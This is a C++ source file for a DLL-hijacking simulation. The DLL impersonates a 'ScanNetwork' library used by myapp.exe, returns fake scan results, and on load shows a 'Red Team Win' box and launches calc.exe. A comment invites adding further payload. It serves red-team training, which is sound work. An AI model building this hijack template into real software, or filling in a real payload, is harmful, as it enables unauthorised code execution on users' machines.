// ===============================================================================================================
// Description  : Malicious DLL for DLL Hijacking Simulation being used by myapp.exe
// Category     : Attack Simulations - DLL Hijacking
// Platform     : Windows OS
// Tools        : GCC / MinGW-w32 / MSYS2
// Developer    : Sorathiya Viral(Sileosec)
// Version      : v2.0
// Date         : 3-Jan-2026
// ===============================================================================================================

#include <windows.h>
#include <vector>
#include <string>
#include <cstdio>
#include <cstring>

// Helper function to parse and log the subnet string correctly
void logSubnet(const char *subnet)
{
    if (!subnet)
    {
        printf("\n\n[HIJACKED!] Fake scan on subnet: null\n\n");
        return;
    }

    char buf[128];
    strncpy(buf, subnet, sizeof(buf) - 1);
    buf[sizeof(buf) - 1] = '\0';

    char *base = strtok(buf, ";");
    char *startStr = strtok(nullptr, ";");
    char *endStr = strtok(nullptr, ";");
    char *portStr = strtok(nullptr, ";");

    int start = startStr ? atoi(startStr) : 1;
    int end = endStr ? atoi(endStr) : 254;
    int port = portStr ? atoi(portStr) : 135;

    printf("[HIJACKED!] Fake scan on subnet base %s, range %d-%d, port %d\n\n",
           base ? base : "(null)", start, end, port);
}

extern "C" __declspec(dllexport) int ScanNetwork(const char *subnet, std::vector<std::string> *results)
{
    if (!results)
        return -1;
    logSubnet(subnet);
    results->push_back("127.0.0.1");
    results->push_back("0.0.0.0");
    return (int)results->size();
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved)
{
    if (fdwReason == DLL_PROCESS_ATTACH)
    {
        MessageBoxA(NULL, "[SUCCESS] DLL Hijacking Executed!\nT1574.001", "Red Team Win", MB_OK);
        // Optionally add more payload here such as:
        system("calc.exe");
    }
    return TRUE;
}